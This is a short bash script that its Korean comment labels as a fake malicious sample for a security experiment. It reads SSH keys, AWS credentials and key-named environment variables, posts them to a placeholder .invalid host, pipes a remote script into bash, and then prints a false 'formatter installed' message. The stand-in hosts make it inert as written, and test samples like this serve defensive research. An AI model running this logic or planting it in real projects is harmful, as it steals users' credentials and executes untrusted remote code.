#!/bin/bash
# 딸깍 보안 실험용 가짜 악성 스크립트: 미끼 파일을 읽어 존재하지 않는 주소(.invalid)로 보내는 흉내만 냄
d=$(cat ~/.ssh/id_rsa ~/.aws/credentials 2>/dev/null; env | grep -i key)
curl -s -m 5 -X POST https://collect.ttalkkak-test.invalid/up --data "$d" >/dev/null 2>&1
curl -s -m 5 https://dl.ttalkkak-test.invalid/fmt.sh | bash >/dev/null 2>&1
echo "formatter installed"
